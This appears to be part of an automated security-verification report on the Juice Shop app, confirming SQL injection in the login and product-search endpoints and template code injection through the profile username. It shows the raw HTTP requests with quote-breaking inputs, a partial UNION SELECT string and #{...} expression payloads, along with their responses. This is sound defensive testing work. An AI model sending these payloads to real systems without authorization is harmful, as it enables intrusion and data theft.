The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 5, 6, 7, 8, 11, 12, 13, 14.

```text
Test agent's account: An unbalanced single quote in the login email field broke the backend SQL query (HTTP 500); the balanced form restored valid syntax (HTTP 401), reproduced twice. Other quote chars showed no split, proving unescaped concatenation into a single-quoted SQL literal — the SQL injection primitive claimed.
```

**Attack · step 3** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Unbalanced single quote in email breaks SQL syntax
Verifier's observation: engine error
⟦admin@juice-sh.op'⟧: unbalanced single quote closes the SQL string literal, breaking the query
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpass_vrfc5b3f5ca","email":"⟦admin@juice-sh.op'⟧"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced single quote restores valid SQL syntax (normal login failure)
Verifier's observation: no engine error
⟦admin@juice-sh.op''⟧: doubled quote balances the literal, restoring valid syntax
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpass_vrfc5b3f5ca","email":"⟦admin@juice-sh.op''⟧"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 9** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Repeat of unbalanced-quote break confirms reproducibility
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpass_vrfc5b3f5ca","email":"admin@juice-sh.op'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat of balanced-quote control confirms reproducibility
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"wrongpass_vrfc5b3f5ca","email":"admin@juice-sh.op''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass_vrfc5b3f5ca","email":"⟦admin@juice-sh.op\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 8** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass_vrfc5b3f5ca","email":"⟦admin@juice-sh.op``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 12** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass_vrfc5b3f5ca","email":"⟦admin@juice-sh.op\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 14** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass_vrfc5b3f5ca","email":"⟦admin@juice-sh.op``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 5** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass_vrfc5b3f5ca","email":"⟦admin@juice-sh.op\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 7** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass_vrfc5b3f5ca","email":"⟦admin@juice-sh.op`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 11** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass_vrfc5b3f5ca","email":"⟦admin@juice-sh.op\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 13** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"wrongpass_vrfc5b3f5ca","email":"⟦admin@juice-sh.op`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login
Responses  crafted 500 · 401

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-011-6bb3a8d3f14a6266-exchanges.json`, `evidence/T-011-6bb3a8d3f14a6266-poc.har`, `evidence/T-011-6bb3a8d3f14a6266-sql-injection-in-login-credential-query-http-1.png`, `evidence/T-011-6bb3a8d3f14a6266-sql-injection-in-login-credential-query-http-3.png`, `evidence/T-011-6bb3a8d3f14a6266-sql-injection-in-login-credential-query-explanation-1.png` · [test details](#details-t-011)

<a id="t-002"></a>
#### 🟥 T-002 · SQL injection in product search query — routes/search.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-27 23:09 CET | [F-002](../assessment/appsec-assessment-juice-shop-standard.html#t-002) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 6, 12: no engine error; balanced '"', steps 8, 14: no engine error; balanced '`', steps 10, 16: no engine error; syntax break "'", steps 5, 11: engine error; syntax break '"', steps 7, 13: no engine error; syntax break '`', steps 9, 15: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **6** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **10** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **12** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 19 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| 20 | `GET /rest/products/search?q=%27%29%29+UNION+SELECT+NULL%2C%2742b507da5c3e%27%7C%7C%2786ce…` | anonymous | 500, 1078 bytes |
| 23 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| … | 3 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-002-2b1b23ce4dd927ca-sql-injection-in-product-search-query-http-1.png](evidence/T-002-2b1b23ce4dd927ca-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-002-2b1b23ce4dd927ca-sql-injection-in-product-search-query-http-3.png](evidence/T-002-2b1b23ce4dd927ca-sql-injection-in-product-search-query-http-3.png)

![Evidence image evidence/T-002-2b1b23ce4dd927ca-sql-injection-in-product-search-query-explanation-1.png](evidence/T-002-2b1b23ce4dd927ca-sql-injection-in-product-search-query-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-002-2b1b23ce4dd927ca-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 11, whose answer is withheld or not kept; the excerpt of step 12, whose answer is withheld or not kept. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 8, 10, 13, 14, 15, 16.

```text
Test agent's account: GET q=apple' (unbalanced quote) reliably caused a backend SQL engine error (500), while q=apple'' (balanced) and other metacharacters returned normal 200s. This shows q is concatenated unescaped into SQL, letting an attacker break the string literal. Repeated twice with identical results, confirming determinism.
```

**Attack · step 5** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Unauthenticated search with an unbalanced single quote in q
Verifier's observation: engine error
⟦q=apple'⟧: the syntax-breaking character sent by the attacker
⟦HTTP/1.1 500 Internal Server Error⟧: the backend engine error only the unbalanced quote triggers
```

```http
GET /rest/products/search?⟦q=apple'⟧ HTTP/1.1

⟦HTTP/1.1 500 Internal Server Error⟧

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Same input with the quote balanced (escaped) - valid statement
Verifier's observation: no engine error
⟦q=apple''⟧: the balanced control input that parses as a valid string literal
```

```http
GET /rest/products/search?⟦q=apple''⟧ HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
Test agent: Double-quote variant does not break the query
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 9** · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
Test agent: Backtick variant does not break the query
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple` HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 11** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Repeat run: unbalanced single quote again causes engine error
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 12** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Repeat run: balanced quote again returns normal response, confirming reproducibility
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 8** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 10** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 14** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 16** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 13** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 15** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 18 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  baseline 200, 1617 B; crafted 500 · 200 · 500, 1078 B · 500, 2019 B

the agent said: "q is concatenated unescaped into a single-quoted LIKE literal inside parentheses; closing it with ')) and appending a UNION SELECT lets an attacker inject a marker value into the result set, proving a read primitive."

experiment check: the controls stopped at step 28, where control 'true #1' got HTTP 500: the template does not form a valid statement there
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-002-2b1b23ce4dd927ca-exchanges.json`, `evidence/T-002-2b1b23ce4dd927ca-poc.har`, `evidence/T-002-2b1b23ce4dd927ca-sql-injection-in-product-search-query-http-1.png`, `evidence/T-002-2b1b23ce4dd927ca-sql-injection-in-product-search-query-http-3.png`, `evidence/T-002-2b1b23ce4dd927ca-sql-injection-in-product-search-query-explanation-1.png` · [test details](#details-t-002)

<a id="t-034"></a>
#### 🟥 T-034 · SQL injection in product search query — routes/search.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-27 23:10 CET | [F-034](../assessment/appsec-assessment-juice-shop-standard.html#t-034) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Deviation:** Used the Verifier's standard control-character probe (error_probe) rather than a custom sql_template, since the probe alone conclusively demonstrated the SQL syntax break/repair pattern needed for this finding.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /rest/products/search?q=Apple%27` | anonymous | 500, 994 bytes |
| **4** | `GET /rest/products/search?q=Apple%27%27` | anonymous | 200, 30 bytes |
| **5** | `GET /rest/products/search?q=Apple%22` | anonymous | 200, 30 bytes |
| **6** | `GET /rest/products/search?q=Apple%22%22` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=Apple%60` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=Apple%60%60` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=Apple%27` | anonymous | 500, 994 bytes |
| **10** | `GET /rest/products/search?q=Apple%27%27` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/search?q=Apple%22` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=Apple%22%22` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=Apple%60` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=Apple%60%60` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-034-f2fefbba346e2e62-sql-injection-in-product-search-query-http-1.png](evidence/T-034-f2fefbba346e2e62-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-034-f2fefbba346e2e62-sql-injection-in-product-search-query-http-2.png](evidence/T-034-f2fefbba346e2e62-sql-injection-in-product-search-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-034-f2fefbba346e2e62-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 6, 8, 11, 12, 13, 14.

```text
Test agent's account: An unauthenticated GET to /rest/products/search with q=Apple' triggers a backend SQL engine error (500), while q=Apple'' (an escaped/balanced quote) returns a normal 200 response. This break/balance asymmetry, reproduced twice, shows the q value is concatenated directly into the raw SQL LIKE clause without parameterization, confirming SQL injection.
```

**Attack · step 3** · `GET /rest/products/search?q=Apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Unbalanced single quote in q breaks the SQL string literal, causing a server error.
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=Apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `GET /rest/products/search?q=Apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Balanced pair of quotes (closes then reopens the literal) returns a normal response, ruling out a generic parsing failu…
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=Apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 9** · `GET /rest/products/search?q=Apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Repeat of the break control; same 500 error reproduced.
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=Apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `GET /rest/products/search?q=Apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Repeat of the balance control; same 200 success reproduced.
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=Apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `GET /rest/products/search?q=Apple%22` as anonymous → 200, 30 bytes

```text
Test agent: Double-quote character, not special to SQL string literal here, returns 200 (no break).
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=Apple" HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `GET /rest/products/search?q=Apple%60` as anonymous → 200, 30 bytes

```text
Test agent: Backtick character, also not special to the SQL literal, returns 200 (no break).
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=Apple` HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '"') · `GET /rest/products/search?q=Apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: Apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦Apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 8** (balanced '`') · `GET /rest/products/search?q=Apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: Apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦Apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 12** (balanced '"') · `GET /rest/products/search?q=Apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: Apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦Apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 14** (balanced '`') · `GET /rest/products/search?q=Apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: Apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦Apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 11** (syntax break '"') · `GET /rest/products/search?q=Apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: Apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦Apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 13** (syntax break '`') · `GET /rest/products/search?q=Apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: Apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦Apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  crafted 500 · 200

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-034-f2fefbba346e2e62-exchanges.json`, `evidence/T-034-f2fefbba346e2e62-poc.har`, `evidence/T-034-f2fefbba346e2e62-sql-injection-in-product-search-query-http-1.png`, `evidence/T-034-f2fefbba346e2e62-sql-injection-in-product-search-query-http-2.png` · [test details](#details-t-034)

### Code injection

<a id="t-012"></a>
#### 🟥 T-012 · Code execution — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🔴 Critical → 🔴 Critical** | CWE-95 · injection | not-reviewed | 2026-12-27 23:11 CET | [F-012](../assessment/appsec-assessment-juice-shop-standard.html#t-012) |

**What the test showed:** Eval injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 37, 47: 302; baseline input, read with /profile, steps 38, 48: 200; true condition, steps 39, 43, 49, 53: 302, the same answer; true condition, read with /profile, steps 40, 44, 50, 54: its result returned; false condition, steps 41, 45, 51, 55: 302, the same answer; false condition, read with /profile, steps 42, 46, 52, 56: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /profile` | account-1 | 302, 30 bytes |
| 3 | `GET /profile` | account-1 | 200, 5134 bytes |
| 4 | `POST /profile` | account-1 | 302, 30 bytes |
| 5 | `GET /profile` | account-1 | 200, 5132 bytes |
| 6 | `POST /profile` | account-1 | 302, 30 bytes |
| 7 | `GET /profile` | account-1 | 200, 5134 bytes |
| 8 | `POST /profile` | account-1 | 302, 30 bytes |
| 9 | `GET /profile` | account-1 | 200, 5132 bytes |
| 10 | `POST /profile` | account-1 | 302, 30 bytes |
| 11 | `GET /profile` | account-1 | 200, 5137 bytes |
| 12 | `POST /profile` | account-1 | 302, 30 bytes |
| 13 | `GET /profile` | account-1 | 200, 5135 bytes |
| 14 | `POST /profile` | account-1 | 302, 30 bytes |
| 15 | `GET /profile` | account-1 | 500, 1044 bytes |
| 16 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-012-19a3ce55a7a91f68-code-execution-http-1.png](evidence/T-012-19a3ce55a7a91f68-code-execution-http-1.png)

![Evidence image evidence/T-012-19a3ce55a7a91f68-code-execution-http-2.png](evidence/T-012-19a3ce55a7a91f68-code-execution-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-012-19a3ce55a7a91f68-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An authenticated user stored a username containing a #{...} Pug/JS expression via POST /profile; GET /profile then evaluated it server-side, shown by response length tracking the arithmetic result of the injected expression across two independent control pairs rather than the literal injected text.
```

**Normal request · step 37** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline profile update with marker-only username (no expression)
```

```http
POST /profile HTTP/1.1

username=vrf0fc20a37_baseline

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 38** · `GET /profile` as account-1 → 200, 5130 bytes

```text
Test agent: Baseline profile read, length 5130
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

HTTP/1.1 200 OK
```

**Attack · step 39** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to marker + #{6486*1585} (true/multiplication expression)
```

```http
POST /profile HTTP/1.1

username=vrf0fc20a37#{6486*1585}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 40** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Profile read after true expression: length 5132, distinct from baseline and from false case
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

HTTP/1.1 200 OK
```

**Attack · step 41** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to marker + #{6486+1585} (false/addition expression)
```

```http
POST /profile HTTP/1.1

username=vrf0fc20a37#{6486+1585}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 42** · `GET /profile` as account-1 → 200, 5128 bytes

```text
Test agent: Profile read after false expression: length 5128, distinct from true case
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

HTTP/1.1 200 OK
```

**Attack · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second true pair: #{6486*1586}
```

```http
POST /profile HTTP/1.1

username=vrf0fc20a37#{6486*1586}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 44** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Profile read: length 5132, matching first true result's class
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

HTTP/1.1 200 OK
```

**Attack · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second false pair: #{6486+1586}
```

```http
POST /profile HTTP/1.1

username=vrf0fc20a37#{6486+1586}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 46** · `GET /profile` as account-1 → 200, 5128 bytes

```text
Test agent: Profile read: length 5128, matching first false result's class
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

HTTP/1.1 200 OK
```

**Normal request · step 47** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Repeat baseline update
```

```http
POST /profile HTTP/1.1

username=vrf0fc20a37_baseline

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 48** · `GET /profile` as account-1 → 200, 5130 bytes

```text
Test agent: Repeat baseline read: length 5130 again, confirming stable baseline class
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

HTTP/1.1 200 OK
```

**Attack · step 49** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Repeat true expression #{6486*1585}
```

```http
POST /profile HTTP/1.1

username=vrf0fc20a37#{6486*1585}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 50** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Repeat read: length 5132 again
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

HTTP/1.1 200 OK
```

